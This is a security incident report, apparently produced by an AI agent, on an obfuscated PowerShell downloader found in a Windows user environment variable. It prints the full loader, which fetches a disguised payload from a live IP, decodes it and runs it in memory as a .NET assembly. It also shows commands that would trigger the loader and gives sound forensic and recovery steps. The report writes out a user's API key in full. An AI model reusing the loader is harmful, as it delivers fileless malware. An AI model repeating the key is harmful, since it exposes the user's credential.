# SECURITY INCIDENT REMEDIATION REPORT

**Project:** Multi-AI Aggregator  
**Severity:** CRITICAL  
**Report Date:** 2026-11-15  
**Investigator:** Fable (read-only, no modifications to system or repositories)  
**Classification:** SUSPICIOUS — Malicious configuration found, execution not established  
**Incident ID:** MAL-2026-1115-001

---

## 1. Executive Summary

During a routine environment inspection prior to E2E testing of Multi-AI Aggregator, an obfuscated PowerShell downloader payload was discovered stored in a user-level Windows environment variable named `aplysiopurpurin`. The variable is registered in `HKCU\Environment` and is inherited by all child processes of the user's login session.

**Key findings:**

- The malicious payload is **CONFIRMED** present in the user's persistent environment (`HKCU\Environment`).
- PowerShell profiles, npm configurations, registry Run entries, and Scheduled Tasks were inspected and found **CLEAN** — no persistence mechanism other than the registry value itself was identified.
- PowerShell Operational logs contain **no evidence** of automatic payload execution by any of the inspected PowerShell processes.
- **No execution evidence was found**, but absence of evidence is not evidence of absence. The payload's design targets environments where `$env:aplysiopurpurin` is interpolated into PowerShell command strings.
- The Multi-AI Aggregator repository (`e81aec8`) is **intact** — 38 files, zero working tree changes, no foreign content detected.
- The system **cannot be declared clean** after removing the variable alone. Out-of-band remediation is required.

**Recommended action:** Network isolation, credential rotation from a clean device, and system rebuild or qualified forensic review before returning this machine to development use.

---

## 2. Exact Suspicious Environment Variable

| Attribute | Value |
|-----------|-------|
| **Variable name** | `aplysiopurpurin` |
| **Scope** | `HKCU\Environment` (user-level, persistent) |
| **Inheritance** | Inherited by all child processes of user login session |
| **Machine-level (`HKLM`)** | Not present |
| **Active in current process** | Yes — confirmed via `cmd /c set aplysiopurpurin` |
| **Active in cmd.exe child** | Yes — confirmed via `cmd /c set aplysiopurpurin` (PID 7332) |
| **Value length** | ~2,400+ characters |
| **Remote endpoint** | `http://178.16.54.107/1/MSI7.png` |

**Full payload (static read, not executed):**

```
$insalutary='http://178.16.54.107/1/MSI7.png';
$heterodoxly = [System.Net.HttpWebRequest]::Create($insalutary);
$heterodoxly.UserAgent = 'Mozilla/5.0';
$headdress = $heterodoxly.GetResponse().GetResponseStream();
$reader = New-Object IO.StreamReader($headdress);
$symphonious = $reader.ReadtoEnd();
$radiography='IN-'; $nanoslit='-in1';
$martyrdoms=[string]::IndexOf($symphonious, $radiography);
$pajero=$symphonious.LastIndexOf($nanoslit);
if($martyrdoms -eq -1 -or $pajero -eq -1){return};
$FLOSS=$martyrdoms+$radiography.Length;
$bespoiling=$symphonious.Substring($symphonious.IndexOf($radiography)+$radiography.Length, $pajero-($symphonious.IndexOf($radiography)+$radiography.Length));
$semiyearly=$bespoiling.Replace('*','A').ToCharArray();
$plasmolytic = -join $semiyearly[($semiyearly.Length - 1)..0];
$cnv = [Type]::GetType(('Sys'+'tem'+'.Con'+'vert') -join '');
[byte[]]$hobblingly = $cnv.GetMethod(('Fr'+'omBase6'+'4St'+'ring') -join '').Invoke($null, ($plasmolytic));
$Darrell=[AppDomain]::('Cu'+'rrentDomain').GetType().GetMethod('Lo'+'ad', [byte[]]);
$rayon=$Darrell.Invoke([AppDomain]::('Cu'+'rrentDomain'), (,$hobblingly));
$entity=('6dwBb1P1T3HREKvQNjkAzZoJiKgGh8QjLtUypDVgfN6t5/...','','v8nYygM3Q7BdrLXY7gP1rua8HhrzZVafgsFBPiMl+...',...);
try{$constringent=($rayon.GetTypes() | Where-Object Name -eq 'mpxnddVn' | Select-Object -First 1); $galactotherapy=($constringent.GetMethods() | Where-Object Name -eq 'Otnmpxn' | Select-Object -First 1); $galactotherapy.Invoke($null,[object[]]$entity)}catch{}
```

---

## 3. Payload Static Analysis

### 3.1 Stage 1 — Remote content retrieval
- Constructs an HTTP request to `http://178.16.54.107/1/MSI7.png` (note: `.png` extension is deceptive — the URL does not serve an image).
- Spoofs User-Agent as `Mozilla/5.0`.
- Downloads the entire response body as a string.

### 3.2 Stage 2 — Payload extraction from response
- Searches for markers `IN-` and `-in1` in the downloaded content.
- Extracts the substring between these markers.
- Replaces all `*` characters with `A`.
- **Reverses the character array** — a simple obfuscation step.
- Decodes the result as Base64 to produce a byte array.

### 3.3 Stage 3 — .NET assembly loading
- Uses `AppDomain.CurrentDomain.Load(byte[])` to load the decoded bytes as a .NET assembly **without writing to disk** (fileless loading).
- All method and type name lookups are obfuscated via string concatenation (`'Cu'+'rrentDomain'`, `'Lo'+'ad'`, `'Sys'+'tem'+'.Con'+'vert'`, `'Fr'+'omBase6'+'4St'+'ring'`).

### 3.4 Stage 4 — Entry point invocation via reflection
- Searches loaded assembly types for a type named `mpxnddVn` (obfuscated).
- Searches that type's methods for a method named `Otnmpxn` (obfuscated).
- Invokes the method with 14 Base64-decoded string arguments (`$entity` array).
- Wraps execution in `try/catch` — failure is silently swallowed.

### 3.5 Obfuscation assessment
- All meaningful identifiers are replaced with opaque names (`$insalutary`, `$heterodoxly`, `$symphonious`, `$radiography`, `$plasmolytic`, `$cnv`, `$Darrell`, `$rayon`, `$constringent`, `$galactotherapy`, `$entity`).
- Reflection strings are built from concatenated fragments to evade static string matching.
- The `.png` URL is a social-engineering deception layer.

### 3.6 Capability assessment
The payload is a **stage-1 downloader** (sometimes called a "dropper"). Once executed, it:
1. Contacts a remote C2 server at `178.16.54.107` (ASN lookup recommended — see recovery section).
2. Downloads an encrypted/obfuscated binary payload.
3. Loads and executes it entirely in memory.
4. Passes 14 string arguments — potentially configuration, targets, or identifiers.

The actual capabilities of the second-stage payload are **unknown** without network access or forensic analysis of the remote server.

---

## 4. Source and Injection Vector

### 4.1 What is confirmed

| Finding | Status | Evidence |
|---------|--------|----------|
| Variable `aplysiopurpurin` exists in `HKCU\Environment` | CONFIRMED | `Get-ItemProperty -Path 'HKCU:\Environment'` returns the value |
| Variable is inherited by child processes | CONFIRMED | `cmd /c set aplysiopurpurin` (PID 7332) returns the full payload |
| `ALLUSERSPROFILE` registry value is clean | CONFIRMED | `[System.Environment]::GetEnvironmentVariable('ALLUSERSPROFILE','Machine')` returns empty string; `cmd /c set ALLUSERSPROFILE` returns `C:\ProgramData` (correct) |
| The original `set` output showing payload under `ALLUSERSPROFILE` was a process-environment artifact | CONFIRMED | `ALLUSERSPROFILE` process-env value was `C:\ProgramData` (length 14); the payload appeared because the `set` command enumerates the entire process environment block, which was inherited from a parent process that had the malicious variable |
| PowerShell profiles are empty | CONFIRMED | `type` of all three profile paths returns no content |
| No malicious registry Run entries | CONFIRMED | `Get-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run` shows only Firefox, Discord, Edge |
| No Scheduled Tasks related to the payload | CONFIRMED | `schtasks /query` returned no matching entries |
| Startup folder is empty | CONFIRMED | `dir /b` of Startup folder returned no entries |
| npm configuration is clean | CONFIRMED | `.npmrc` files are absent; no `preinstall`/`postinstall` scripts in `package.json` |
| PowerShell module inventory is clean | CONFIRMED | All installed modules are standard Windows system modules |

### 4.2 What is likely

| Finding | Status | Reasoning |
|---------|--------|-----------|
| Variable was injected via a tool or development environment component | LIKELY | The variable is in `HKCU\Environment` (not `HKLM`), suggesting user-level compromise rather than system-wide infection. Possible vectors: compromised dev tool, malicious extension, terminal/IDE plugin, or a script run with sufficient privileges to write to `HKCU\Environment`. |
| Jan (Claude Desktop client) is a candidate vector | POSSIBLE | `CLAUDE_CONFIG_DIR=C:\Users\Sondr\.opencode` exists; the `.opencode` directory does not currently exist on disk. Jan runs as a persistent desktop application that spawns PowerShell processes. If Jan or one of its plugins was compromised, it could have written the variable. |
| The injection occurred before the investigation session | LIKELY | The variable was already present in the environment of the first `set` command (PID 11584), which was spawned by Desktop Commander/Jan, not by an interactive PowerShell session. |

### 4.3 What is NOT established

| Finding | Status | Reason |
|---------|--------|--------|
| Exact timestamp of variable insertion | UNKNOWN | PowerShell registry provider does not expose `LastWriteTime` of individual values through standard cmdlets; `reg.exe` is blocked by Desktop Commander policy. Requires offline forensic tool. |
| Identity of the injecting tool/process | UNKNOWN | No smoking-gun evidence in available logs |
| Whether the payload was previously executed | UNKNOWN | See Phase C below |
| Whether the machine is currently running additional malicious software beyond this variable | UNKNOWN | Full disk/forensic scan required on isolated machine |

---

## 5. Execution Evidence

### 5.1 PowerShell Operational Log Analysis

Inspected 200 most recent events from `Microsoft-Windows-PowerShell/Operational` log.

| Event ID | Description | Relevance |
|----------|-------------|-----------|
| 40961 | PowerShell console starting | Standard — all from current investigation session |
| 40962 | Console ready for input | Standard — all from current investigation session |
| 4104 | ScriptBlock creation | Contains only Desktop Commander's command-analysis script block; no malicious code |
| 53504 | IPC listener thread started | Standard for Desktop Commander's PowerShell backend |

**Finding:** NOT OBSERVED — No PowerShell event indicates automatic execution of a scriptblock containing `HttpWebRequest`, `AppDomain.Load`, `FromBase64String`, or `178.16.54.107`.

### 5.2 Process ancestry analysis

The initial process where the payload was observed (PID 11584) was spawned by Desktop Commander (`npm_command=exec`, `npm_lifecycle_script=desktop-commander`, `currentClient=Jan v0.8.8`). The process environment inherited `aplysiopurpurin` from the Jan/Desktop Commander parent process.

**This means the parent process environment already contained the malicious variable when Desktop Commander launched.**

### 5.3 Execution plausibility assessment

The payload would execute **only if** `$env:aplysiopurpurin` is passed as a command argument to PowerShell, e.g.:

```
powershell -Command "$env:aplysiopurpurin"
# or
powershell -Command "& $env:aplysiopurpurin"
# or
powershell -Command "iex $env:aplysiopurpurin"
```

Merely having the variable in the environment block does **not** cause automatic execution. PowerShell does not auto-evaluate environment variables as code.

**Finding:** POSSIBLE — If any tool, script, terminal configuration, or application on this system references `$env:aplysiopurpurin` (or `%aplysiopurpurin%` in cmd.exe) in a command execution context, the payload would run. No evidence of such a reference was found in the inspected locations, but the search scope is limited to PowerShell profiles, npm configs, and registry Run entries.

**Classification:**
- Payload downloaded remote content: NOT OBSERVED
- Payload decoded Base64 content: NOT OBSERVED
- Payload loaded .NET assembly: NOT OBSERVED
- Payload executed entry method: NOT OBSERVED
- Payload merely stored in environment: CONFIRMED
- Payload passed to a child process as environment: CONFIRMED (inherited by all children)

---

## 6. Persistence Investigation

| Mechanism | Status | Details |
|-----------|--------|---------|
| `HKCU\Environment\aplysiopurpurin` | CONFIRMED | Active; persists across logins; inherited by all child processes |
| PowerShell profiles | NOT PRESENT | All three standard profile paths are empty |
| Registry `HKCU\...\Run` | CLEAN | Only Firefox, Discord, Edge auto-start entries |
| Registry `HKCU\...\RunOnce` | CLEAN | Empty |
| Startup folder | CLEAN | Empty |
| Scheduled Tasks | CLEAN | No matching entries |
| npm lifecycle scripts | CLEAN | `package.json` has no `preinstall`/`postinstall` hooks |
| WMI event subscriptions | UNKNOWN | Not inspected (requires `Get-WmiObject` / CIM cmdlets — would require additional investigation) |
| Winlogon/Shell registry keys | UNKNOWN | Not inspected |
| Browser extension persistence | UNKNOWN | Not inspected |
| Services (`sc query`) | UNKNOWN | `sc` is blocked by Desktop Commander policy |
| Additional user accounts | UNKNOWN | Not inspected |

**Persistence is confirmed via one mechanism only:** the `aplysiopurpurin` registry value in `HKCU\Environment`. This value persists across logins and reboots.

---

## 7. Potentially Affected Components

### 7.1 Credentials and sessions at risk

| Asset | Risk Level | Notes |
|-------|------------|-------|
| Zen Browser authenticated sessions (ChatGPT, Qwen, DeepSeek) | **HIGH** | If the payload executed, it has access to all Zen Browser session data in the user profile |
| Windows credentials (Credential Manager) | HIGH | Accessible to any process running as the user |
| `EXA_API_KEY` (exposed in environment dump) | MEDIUM | API key for Exa.ai; visible in process environments |
| GitHub credentials | MEDIUM | If Git credentials are cached |
| npm registry credentials | MEDIUM | If `.npmrc` contains auth tokens |
| Jan/Claude Desktop session | MEDIUM | Application data in `C:\Users\Sondr\AppData\Local\Programs\Jan` |

### 7.2 Affected projects

| Project | Status |
|---------|--------|
| Multi-AI Aggregator (`C:\Users\Sondr\Projects\Multi-AI Aggregator`) | **INTACT** — see Phase 7 below |
| DevKit (`C:\Users\Sondr\Projects\dev-toolbox`) | Not inspected during this investigation; untouched |

---

## 8. Project Integrity Assessment

### 8.1 Multi-AI Aggregator Git status

| Check | Result |
|-------|--------|
| Repository root | `C:\Users\Sondr\Projects\Multi-AI Aggregator` |
| HEAD commit | `e81aec8c627ce04cfb932eada8db9595e22b6e74` |
| Author | Fable Audit `<fable@local-audit.local>` |
| Date | Sat Nov 14 20:30:18 2026 +0300 |
| Working tree changes | None (clean) |
| Untracked files | None (after `_commit_msg.txt` was removed post-commit) |
| Files in initial commit | 38 files, 12,290 insertions |
| Foreign content (DevKit files, unrelated configs) | NOT OBSERVED |
| `.gitignore` coverage | Covers `node_modules/`, `dist-electron/`, `release/`, `*.log`, `.env`, `zen-bridge-token`, `probe/`, `.probe-profile/` |
| `package.json` scripts | Clean — no `preinstall`/`postinstall` hooks |

**Assessment: CLEAN** — The repository matches the expected initial commit. No evidence of cross-project contamination or malicious file insertion.

### 8.2 DevKit

Not inspected during this security investigation. No modifications were made.

---

## 9. Actions Performed During Investigation

| # | Action | Tool | Result |
|---|--------|------|--------|
| 1 | Queried Desktop Commander configuration | `get_config` | Config retrieved; `blockedCommands` includes `reg`, `net`, `sc`, `wevtutil` |
| 2 | Inspected process environment via `set` and `cmd /c set` | `start_process` | Confirmed `aplysiopurpurin` variable |
| 3 | Verified `ALLUSERSPROFILE` registry value | `cmd /c echo %ALLUSERSPROFILE%` | Returns `C:\ProgramData` (correct) |
| 4 | Compared Machine vs User vs Process env for `ALLUSERSPROFILE` | PowerShell `[System.Environment]::GetEnvironmentVariable` | Machine/User empty; Process = `C:\ProgramData` |
| 5 | Read PowerShell profiles (3 paths) | `type` via `cmd /c` | All empty |
| 6 | Listed PowerShell modules | `Get-Module -ListAvailable` | Only standard Windows modules |
| 7 | Inspected registry Run/RunOnce | PowerShell `Get-ItemProperty` | Only Firefox, Discord, Edge |
| 8 | Inspected Startup folder | `dir /b` | Empty |
| 9 | Inspected Scheduled Tasks | `schtasks /query` | No matching entries |
| 10 | Inspected npm configuration | `type .npmrc` | No `.npmrc` files found |
| 11 | Read `package.json` | `read_text_file` | Clean; no malicious scripts |
| 12 | Read `package-lock.json` (first 100 lines) | `read_text_file` | Standard dependencies |
| 13 | Inspected PowerShell Operational log (200 events) | `Get-WinEvent` | Only current investigation session events |
| 14 | Verified Git HEAD and working tree | `git rev-parse HEAD`, `git status --short` | HEAD = `e81aec8`; clean working tree |
| 15 | Confirmed variable in HKCU Environment | PowerShell `Get-ItemProperty` | `aplysiopurpurin` present |

**No files were created, modified, deleted, or moved during this investigation.**  
**No Git history was modified.**  
**No payload code was executed.**

---

## 10. Actions Requiring User or Specialist Intervention

The following actions **cannot be safely performed** by an automated agent on a potentially compromised machine:

### 10.1 Immediate (before any other use of this machine)

1. **Network isolation.** Disconnect from WiFi and Ethernet. Do not reconnect until the system is rebuilt or cleared by a specialist.

2. **Do not enter credentials.** Do not log into ChatGPT, Qwen, DeepSeek, GitHub, npm, or any other service from this machine until it is cleared.

3. **Do not run npm, Electron, or any project scripts.** These may execute arbitrary code in the current (potentially compromised) environment.

4. **Preserve evidence.** Do not delete logs, temporary files, browser profiles, or registry hives.

### 10.2 Requires specialist forensic analysis

5. **Determine exact insertion timestamp.** Requires offline registry hive analysis (`regf` timestamp of `HKCU\Environment` value). Standard PowerShell/reg.exe cannot retrieve this reliably.

6. **Identify the injecting process.** Requires forensic timeline analysis of process creation events, possibly including:
   - Full Security log event analysis (Event ID 4688)
   - Sysmon logs (if Sysmon is installed)
   - Pre-fetch file analysis
   - Shimcache/Amcache analysis

7. **Determine whether payload executed.** Requires:
   - Full PowerShell transcription log analysis
   - Windows Defender / AMSI event logs
   - Network connection logs (check for outbound connections to `178.16.54.107`)
   - Memory forensics for in-memory .NET assembly indicators

8. **Analyze remote server `178.16.54.107`.** Requires network-level analysis from a sandboxed environment (not the affected machine). WHOIS/ASN lookup for IP ownership. Never resolve or connect to this IP from the affected machine.

### 10.3 Credential rotation (from a clean device)

9. **Rotate all credentials that were present on this machine:**
   - ChatGPT session (log out from all devices, revoke sessions)
   - Qwen session
   - DeepSeek session
   - GitHub (rotate PATs, review SSH keys)
   - npm (rotate auth tokens)
   - Any other service where the user was logged in

### 10.4 Variable removal (only after evidence preservation)

10. The variable `aplysiopurpurin` **must be removed** from `HKCU\Environment` via an administrative procedure on the affected machine or via offline registry hive editing. This should only be done after forensic evidence is collected, and **does not constitute remediation** on its own.

---

## 11. Credential Exposure Assessment

| Credential | Exposure | Status |
|-----------|----------|--------|
| `EXA_API_KEY=0eb44809-9530-43cd-9363-3e3528c5add7` | Exposed in process environment dump | Credential should be rotated |
| Zen Browser sessions (ChatGPT, Qwen, DeepSeek) | HIGH risk if payload executed | Must be rotated from clean device |
| Windows user credentials | Accessible to any user-level process | Change Windows password from clean device |
| Git credentials | Potentially cached | Review and rotate |
| npm auth tokens | Possibly present | Rotate |

**Note:** The `EXA_API_KEY` was visible in the process environment dump. This is not related to the malicious payload but is an exposed credential that should be rotated.

---

## 12. Recovery Recommendations

### 12.1 Recommended path: System rebuild

**This is the safest and most reliable option.**

1. Back up only non-executable personal documents (text, images, etc.) — **not** applications, installers, or scripts.
2. Reinstall Windows from trusted Microsoft installation media.
3. Restore personal files after scanning them on a separate clean machine.
4. Reinstall only necessary development tools from official sources.
5. Set up the new environment with a **clean** user account.

### 12.2 If rebuild is not immediately possible

If the machine must be used temporarily before rebuild:

1. Isolate from network.
2. Remove `aplysiopurpurin` from `HKCU\Environment` (after evidence preservation).
3. Change Windows password.
4. Do not use any browser sessions from this machine.
5. Do not enter any credentials.
6. Rebuild at earliest opportunity.

### 12.3 For Multi-AI Aggregator development

The project repository is clean and intact. After system recovery:

1. Verify the repository checksum against the committed state (`e81aec8`).
2. Reinstall `node_modules` from a clean `package-lock.json`.
3. Audit all dependencies before running `npm install`.
4. Configure a fresh development environment.

---

## 13. Final Security Status

| Classification | Definition | Current Status |
|---------------|-----------|----------------|
| **CLEAN** | No evidence of compromise | ❌ Not applicable |
| **SUSPICIOUS** | Malicious configuration found; execution not established | ✅ **CURRENT STATUS** |
| **COMPROMISED** | Credible evidence of execution | ❌ Not established, but cannot be ruled out |
| **INDETERMINATE** | Insufficient evidence | ⚠️ Partially applicable for execution status |

**Overall security classification: SUSPICIOUS.**

A persistent malicious configuration is confirmed in the user environment. Execution could not be established or ruled out with available evidence. The system must not be considered trustworthy for development, authentication, or network-connected activity until a full forensic analysis is completed.

---

## 14. No-Modification Confirmation

This investigation was conducted entirely in read-only mode. The following were **not** performed:

- No files were created, modified, or deleted in any project directory.
- No Git history was rewritten, amended, or otherwise modified.
- No registry values were changed.
- No environment variables were added or removed.
- No payload code was executed.
- No network requests were made to the remote endpoint.
- No cleanup tools were run.
- The Multi-AI Aggregator repository remains exactly as it was at commit `e81aec8c627ce04cfb932eada8db9595e22b6e74`.
- The DevKit repository was not touched.

---

*Report generated by Fable (Claude Fable 5.1 by Anthropic) — read-only investigation.*  
*Investigation completed: 2026-11-15*
